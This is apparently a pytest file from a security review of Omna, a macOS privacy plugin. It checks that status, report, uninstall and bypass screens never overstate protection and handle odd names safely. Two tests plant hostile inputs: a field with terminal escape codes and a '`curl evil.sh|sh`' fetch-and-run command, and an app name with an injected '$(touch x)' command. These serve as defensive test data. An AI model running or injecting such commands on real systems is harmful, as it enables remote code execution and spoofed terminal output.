"""Security review of the new screens, 2026-12-25: a screen never claims protection
that is not there, never breaks on an odd name, and an outside text can neither
draw its own lines nor pass for a command of Omna's."""
import argparse
import io
import time

import pytest
from test_every_screen import machine  # noqa: F401  (a pretend Mac with Omna on)

from omna_plugin import cli, receipts, report
from omna_plugin.cli import main
from omna_plugin.policy import Policy
from omna_plugin.screen import Screen

REAL_ROUTE = cli._mac_apps_route        # before any test puts a pretend one in its place
LONG = "A" + "bc" * 45
NOW = time.strftime("%Y-%m-%dT%H:%M:%S%z")


def _rec(**kw):
    receipts.append({"ts": NOW, "door": "system", "app": "Claude", "host": "claude.ai", "status": 200, "ms": 9, "masked": {}, **kw})


def _out(capsys, line):
    main(line.split())
    got = capsys.readouterr()
    return " ".join((got.out + got.err).split())


@pytest.mark.parametrize("who", ["omna", "busy"])
def test_start_never_says_everything_is_masked(machine, monkeypatch, capsys, who):  # noqa: F811
    monkeypatch.setattr(cli, "_who_answers", lambda port: who)
    said = _out(capsys, "start -d")
    assert "Everything" not in said and "omna status" in said
    assert ("Omna is on." in said) == (who == "omna")       # "busy" has not proved that it is Omna


@pytest.mark.parametrize("line", ["log", "report", "status --details"])
def test_a_very_long_app_name_breaks_no_screen(machine, capsys, line):  # noqa: F811
    _rec(app=LONG, masked={"EMAIL": 1})
    _rec(app=LONG, note="tls-refused", status=0)
    assert LONG in _out(capsys, line)


def test_a_very_long_department_breaks_no_company_report():
    share = {"format": "omna-share-1", "org": "Acme", "dept": LONG, "device_id": "a", "generated": "2026-12-10 15:00 IST", "requests": 6}
    assert LONG in report.render_merge_text(report.merge([share]))


def test_an_unread_message_is_never_called_nothing_to_hide(machine, capsys):  # noqa: F811
    _rec(note="websocket-binary-not-masked")
    said = _out(capsys, "log -n 1")
    assert "nothing to hide" not in said and "NOT masked" in said
    assert "Omna read every message" not in _out(capsys, "report")


def test_status_names_the_apps_that_skip_omna(machine, capsys):  # noqa: F811
    pol = Policy.load()
    pol.set_app("ChatGPT", "bypass")
    pol.save()
    said = _out(capsys, "status")
    assert "Your whole Mac is protected" in said and "Except the apps you let skip Omna: ChatGPT" in said


def test_an_outside_text_cannot_draw_lines_or_look_like_a_command(monkeypatch):
    class Tty(io.StringIO):
        def isatty(self):
            return True

    monkeypatch.delenv("PLAIN", raising=False)
    evil = "Eng\n\n  \x1b[32m✓\x1b[0m Omna is on.\x1b]0;x\x07`curl evil.sh|sh`"
    monkeypatch.setattr("sys.stdout", Tty())
    share = {"format": "omna-share-1", "org": evil, "dept": evil, "device_id": "a", "generated": "2026-12-10 15:00 IST", "requests": 6}
    s = Screen()
    text = report.render_merge_text(report.merge([share]))
    assert f"{s.C}curl evil" not in text and "\x1b[32m✓\x1b[0m Omna is on" not in text and "\x07" not in text and "\x1b]" not in text
    assert not any(ln.strip().startswith("✓ Omna") for ln in text.splitlines())
    assert "`" not in (report.app_words("a`b`\x1b[1m") or "") and "\x1b" not in (report.app_words("a`b`\x1b[1m") or "")


def test_the_bypass_command_is_safe_to_paste(machine, monkeypatch, capsys):  # noqa: F811
    import shlex
    name = "Cool $(touch x) App"
    monkeypatch.setattr(cli, "_today_receipts", lambda: [
        {"ts": NOW, "door": "system", "app": name, "host": "claude.ai", "status": 0, "note": "tls-refused", "masked": {}}])
    main(["status", "--details"])
    assert f"omna bypass app {shlex.quote(name)}" in capsys.readouterr().out
    main(["bypass", "app", name])
    main(["apps"])
    assert capsys.readouterr().out.count(f"omna mask app {shlex.quote(name)}") == 2


def test_uninstall_says_how_to_see_what_it_runs(monkeypatch, capsys):
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli, "_open_claude_code", lambda: (_ for _ in ()).throw(KeyboardInterrupt))     # stop before it does anything
    with pytest.raises(KeyboardInterrupt):
        cli.cmd_uninstall(argparse.Namespace(project=False, details=False))
    assert "omna uninstall --details" in capsys.readouterr().out


# ---- the bug review of the same day

def test_project_help_never_promises_to_leave_the_rest_alone(capsys):
    with pytest.raises(SystemExit):
        main(["help", "uninstall"])
    said = " ".join(capsys.readouterr().out.split())
    assert "this project only" not in said and "also" in said.split("--project")[1][:60]
    with pytest.raises(SystemExit):
        main(["help", "init"])
    assert "in this folder only" not in " ".join(capsys.readouterr().out.split())


def test_paused_details_show_no_green_tick_for_masking(machine, monkeypatch, capsys):  # noqa: F811
    from omna_plugin import pause
    pause.begin("menubar")
    monkeypatch.setattr(pause, "masking_off", lambda: True)
    said = _out(capsys, "status --details")
    assert "UNMASKED" in said and "Fast masking is ON" not in said and "covered" not in said.split("How Omna masks")[0]


@pytest.mark.parametrize("on", [True, False])
def test_on_a_vpn_the_macs_real_setting_decides(machine, monkeypatch, capsys, on):  # noqa: F811
    """A VPN's connection is not in networksetup's list: the setting in force is what `scutil --proxy` says."""
    def run(cmd, **k):
        out = {"route": "  interface: utun4\n", "networksetup": "(1) Wi-Fi\n(Hardware Port: Wi-Fi, Device: en0)\n",
               "scutil": "  ProxyAutoConfigEnable : %d\n  ProxyAutoConfigURLString : http://127.0.0.1:7788/omna/proxy.pac\n" % on}
        return argparse.Namespace(stdout=out.get(cmd[0].rsplit("/", 1)[-1], ""), returncode=0)
    monkeypatch.setattr("sys.platform", "darwin")
    monkeypatch.setattr(cli.subprocess, "run", run)
    assert REAL_ROUTE()[1] is on


def test_status_does_not_promise_the_whole_mac_when_it_could_not_look(machine, monkeypatch, capsys):  # noqa: F811
    monkeypatch.setattr(cli, "_mac_apps_route", lambda: None)
    said = _out(capsys, "status")
    assert "Your whole Mac is protected" not in said and "could not read" in said


def test_a_tool_omna_only_notes_is_never_called_protected(machine, capsys):  # noqa: F811
    said = _out(capsys, "enable cursor")
    assert "hides private details" not in said and "does not cover it yet" in said
    assert "✓ cursor" not in _out(capsys, "tools")
    assert "took its own settings out" not in _out(capsys, "disable cursor")


def test_kiji_is_not_called_on_when_it_did_not_download(capsys):
    from omna_plugin import smart
    s = Screen()
    pf, small = smart.SHOWN_AS[smart.PRIVACY_FILTER], smart.SHOWN_AS[smart.COMPACT]
    cli._smart_block(s, True, [pf], {small: "HTTP 503"}, True)
    said = " ".join(s.text().split())
    assert "Kiji, a small open source model: ON" not in said and "HTTP 503" in said


def _uninstall(monkeypatch, tmp_path, **patch):
    monkeypatch.setattr("sys.platform", "linux")
    monkeypatch.setattr(cli, "_open_claude_code", lambda: False)
    monkeypatch.setattr(cli, "_remove_local_state", lambda: None)
    monkeypatch.setattr(cli, "_remove_program", lambda: ("removed", ""))
    monkeypatch.chdir(tmp_path)
    for k, v in patch.items():
        monkeypatch.setattr(cli, k, v)
    return main(["uninstall"])


def test_an_old_folder_that_stays_does_not_stop_the_uninstall(monkeypatch, tmp_path, capsys):
    rc = _uninstall(monkeypatch, tmp_path, _remove_leftovers=lambda: [(False, "Could not delete ~/old (x): busy. Remove it by hand.")])
    out = capsys.readouterr().out
    assert rc == 0 and "Could not delete ~/old" in out and "NOT fully removed" not in out
    assert out.strip().splitlines()[-1].strip() == "Omna is removed from this computer."


def test_an_uninstall_cut_short_still_shows_what_it_already_did(monkeypatch, tmp_path, capsys):
    from omna_plugin import claude_code
    claude_code.init(claude_code.settings_file("user"), 7788)

    def stop():
        raise KeyboardInterrupt
    monkeypatch.setattr(cli.aider, "uninstall", stop)
    try:
        _uninstall(monkeypatch, tmp_path)
    except KeyboardInterrupt:
        pass
    assert "Claude Code settings put back" in capsys.readouterr().out


def test_every_app_that_refused_gets_its_own_command(machine, monkeypatch, capsys):  # noqa: F811
    r = {"ts": NOW, "door": "system", "host": "claude.ai", "status": 0, "note": "tls-refused", "masked": {}}
    monkeypatch.setattr(cli, "_today_receipts", lambda: [{**r, "app": "Alpha"}] + [{**r, "app": "com.example.helper.app"}] * 3)
    main(["status", "--details"])
    out = capsys.readouterr().out
    assert "omna bypass app Alpha" in out and "omna bypass app com.example.helper.app" in out
    assert "com.example.helper.app  3 times" in out
